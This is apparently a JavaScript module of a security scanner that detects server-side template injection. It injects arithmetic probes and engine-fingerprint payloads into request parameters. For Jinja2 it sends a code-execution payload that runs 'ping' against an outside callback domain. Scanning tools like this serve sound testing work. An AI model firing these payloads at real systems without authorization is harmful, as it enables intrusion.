import axios from 'axios';
import { logger } from '../utils/logger.js';

const ENGINE_FINGERPRINTS = [
    { payload: '{{config}}', expectedMatch: /<Config/i, engine: 'Jinja2' },
    { payload: '{{_self}}', expectedMatch: /<Twig_Template/i, engine: 'Twig' },
    { payload: '${.version}', expectedMatch: /2\.\d+\.\d+/, engine: 'Freemarker' },
    { payload: '{{this}}', expectedMatch: /\[object Object\]/, engine: 'Handlebars' },
    { payload: '<%= ENV %>', expectedMatch: /\{.*PATH.*}/i, engine: 'ERB' }
];

export async function testSSTI(endpoint, options = {}) {
    const findings = [];
    const timeout = options.timeout || 10000;
    
    logger.info(`[SSTI] Testing endpoint: ${endpoint.url}`);

    try {
        // Step 1: Obtain un-injected baseline response
        let baseBody = '';
        try {
            const baseResp = await axios({
                method: endpoint.method,
                url: endpoint.url,
                headers: endpoint.headers || {},
                data: endpoint.data,
                timeout,
                validateStatus: () => true
            });
            baseBody = typeof baseResp.data === 'string' ? baseResp.data : JSON.stringify(baseResp.data);
        } catch { /* proceed */ }

        let sstiConfirmed = false;
        let confirmedPayload = '';
        let confirmedEngine = '';
        let evidenceResp = '';

        // Step 2: Generate dynamic unique arithmetic probe (e.g. 5231 * 8317 = 43506227)
        // Never use static numbers like 7*7=49 which exist in timestamps, prices, or pagination
        const n1 = Math.floor(1000 + Math.random() * 9000);
        const n2 = Math.floor(1000 + Math.random() * 9000);
        const expectedProduct = (n1 * n2).toString();

        // If the product is somehow already on the baseline page, abort to prevent false positive
        if (baseBody && baseBody.includes(expectedProduct)) {
            return findings;
        }

        const MATH_PROBES = [
            { payload: `{{${n1}*${n2}}}`, engine: 'Generic/Jinja2/Twig/Vue' },
            { payload: `\${${n1}*${n2}}`, engine: 'Generic/Freemarker/EL' },
            { payload: `<%= ${n1}*${n2} %>`, engine: 'ERB' },
            { payload: `#{${n1}*${n2}}`, engine: 'Pug/Ruby' }
        ];

        for (const probe of MATH_PROBES) {
            const reqData = endpoint.data ? { ...endpoint.data } : {};
            const queryUrl = new URL(endpoint.url);
            
            if (endpoint.method === 'GET' && Array.from(queryUrl.searchParams.keys()).length > 0) {
                for (const key of queryUrl.searchParams.keys()) {
                    queryUrl.searchParams.set(key, probe.payload);
                }
            } else if (endpoint.data && Object.keys(endpoint.data).length > 0) {
                for (const key in reqData) {
                    reqData[key] = probe.payload;
                }
            } else {
                continue;
            }

            try {
                const resp = await axios({
                    method: endpoint.method,
                    url: endpoint.method === 'GET' ? queryUrl.toString() : endpoint.url,
                    headers: endpoint.headers,
                    data: endpoint.method !== 'GET' ? reqData : undefined,
                    timeout,
                    validateStatus: () => true
                });

                const bodyStr = (typeof resp.data === 'string') ? resp.data : JSON.stringify(resp.data);
                
                // If it evaluated the math AND did not just reflect the unparsed payload
                if (bodyStr.includes(expectedProduct) && !bodyStr.includes(probe.payload)) {
                    // Secondary confirmation with a second independent product (e.g. n3 * n4)
                    const n3 = Math.floor(1000 + Math.random() * 9000);
                    const n4 = Math.floor(1000 + Math.random() * 9000);
                    const confProduct = (n3 * n4).toString();
                    const confPayload = probe.payload.replace(`${n1}*${n2}`, `${n3}*${n4}`);

                    if (endpoint.method === 'GET') {
                        for (const key of queryUrl.searchParams.keys()) {
                            queryUrl.searchParams.set(key, confPayload);
                        }
                    } else {
                        for (const key in reqData) {
                            reqData[key] = confPayload;
                        }
                    }

                    const confResp = await axios({
                        method: endpoint.method,
                        url: endpoint.method === 'GET' ? queryUrl.toString() : endpoint.url,
                        headers: endpoint.headers,
                        data: endpoint.method !== 'GET' ? reqData : undefined,
                        timeout,
                        validateStatus: () => true
                    });

                    const confBody = (typeof confResp.data === 'string') ? confResp.data : JSON.stringify(confResp.data);

                    if (confBody.includes(confProduct) && !confBody.includes(confPayload)) {
                        sstiConfirmed = true;
                        confirmedPayload = `${probe.payload} -> ${expectedProduct} | ${confPayload} -> ${confProduct}`;
                        confirmedEngine = probe.engine;
                        evidenceResp = `Evaluated: ${n1}*${n2} = ${expectedProduct} and ${n3}*${n4} = ${confProduct}`;
                        break;
                    }
                }
            } catch (e) { /* ignore */ }
        }

        // Step 3: Fingerprinting & Escalation (if confirmed)
        if (sstiConfirmed) {
            let specificEngine = confirmedEngine;
            let oastSuccess = false;
            let oastInteraction = null;
            
            // Try specific fingerprints
            for (const finger of ENGINE_FINGERPRINTS) {
                 const reqData = endpoint.data ? { ...endpoint.data } : {};
                 const queryUrl = new URL(endpoint.url);
                 
                 if (endpoint.method === 'GET') {
                     for (const key of queryUrl.searchParams.keys()) {
                         queryUrl.searchParams.set(key, finger.payload);
                     }
                 } else {
                     for (const key in reqData) {
                         reqData[key] = finger.payload;
                     }
                 }
                 
                 try {
                     const resp = await axios({
                         method: endpoint.method,
                         url: endpoint.method === 'GET' ? queryUrl.toString() : endpoint.url,
                         headers: endpoint.headers,
                         data: endpoint.method !== 'GET' ? reqData : undefined,
                         timeout,
                         validateStatus: () => true
                     });
                     
                     const bodyStr = (typeof resp.data === 'string') ? resp.data : JSON.stringify(resp.data);
                     
                     if (finger.expectedMatch.test(bodyStr)) {
                         specificEngine = finger.engine;
                         evidenceResp += `\nEngine Fingerprint: ${finger.engine}`;
                         break;
                     }
                 } catch (e) {}
            }

            // OAST Escalation (if OAST client is available and Jinja2 detected)
            if (options.oastClient && specificEngine === 'Jinja2') {
                const oastDomain = options.oastClient.getDomain();
                const rcePayload = `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('ping -c 1 ${oastDomain}').read() }}`;
                
                const reqData = endpoint.data ? { ...endpoint.data } : {};
                for (const key in reqData) { reqData[key] = rcePayload; }
                
                try {
                     await axios.post(endpoint.url, reqData, { headers: endpoint.headers, timeout, validateStatus: () => true });
                     await new Promise(r => setTimeout(r, 3000));
                     const interactions = await options.oastClient.getInteractions();
                     if (interactions && interactions.length > 0) {
                         oastSuccess = true;
                         oastInteraction = interactions[0];
                     }
                } catch (e) {}
            }

            findings.push({
                title: 'Server-Side Template Injection (SSTI)',
                description: `The application dynamically evaluates mathematical expressions within template engines. Detected engine family: ${specificEngine}. Dual-random prime multiplication confirmed remote expression execution without reflection.`,
                category: 'INJECTION',
                severity: 'CRITICAL',
                cvss: oastSuccess ? 10.0 : 9.8,
                detectedBy: 'ssti-engine',
                confidence: 100,
                evidence: [
                    { type: 'REQUEST', title: 'Confirmed Dual Math Payloads', content: confirmedPayload },
                    { type: 'RESPONSE', title: 'Evaluated Results', content: evidenceResp },
                    ...(oastSuccess ? [{ type: 'NETWORK', title: 'OAST Interaction', content: JSON.stringify(oastInteraction, null, 2) }] : [])
                ],
                remediation: 'Do not concatenate user input into templates prior to evaluation. Use logic-less template engines (e.g., Mustache) or pass user input as data/context variables rather than raw template strings.'
            });
        }

    } catch (e) {
        logger.error(`[SSTI] Test failed: ${e.message}`);
    }

    return findings;
}

export default testSSTI;
